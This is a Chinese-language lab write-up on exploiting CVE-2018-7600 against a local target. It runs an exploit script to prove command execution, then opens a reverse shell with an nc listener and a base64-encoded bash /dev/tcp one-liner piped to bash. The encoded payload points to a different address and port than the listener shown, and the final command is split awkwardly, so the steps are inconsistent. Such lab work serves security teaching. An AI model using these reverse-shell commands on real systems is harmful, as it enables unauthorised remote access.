## 实验一：使用反弹Shell利用CVE-2018-7600

### 步骤一
构建可以接受外部传入利用命令的 Python 利用代码
![](编写python文件.png)

### 步骤二
基于上述利用代码，完成漏洞存在性证明
```bash
python3 exp.py 127.0.0.1 8080 "id"
```
![](验证漏洞存在.png)

### 步骤三
基于 bash 重定向完成反弹 Shell
#### 1. 在你的kali中，使⽤nc监听⼀个端⼝
```bash
nc -lvvp 2333
```
![](监听.png)
#### 2. 将执⾏的命令转换为 base64
```bash
echo 'bash -i >& /dev/tcp/127.0.0.1/2333 0>&1' | base64
```
![](转换为base64.png)
#### 3. 打开⼀个新终端，利⽤PoC脚本完成反弹Shell
```bash
python3 exp.py 127.0.0.1 8080 "echo
```
```bash
'YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4zNy4xMjkuNS80NDQ0IDA+JjEK' | base64 -d | bash -i
```
![](完成反弹.png)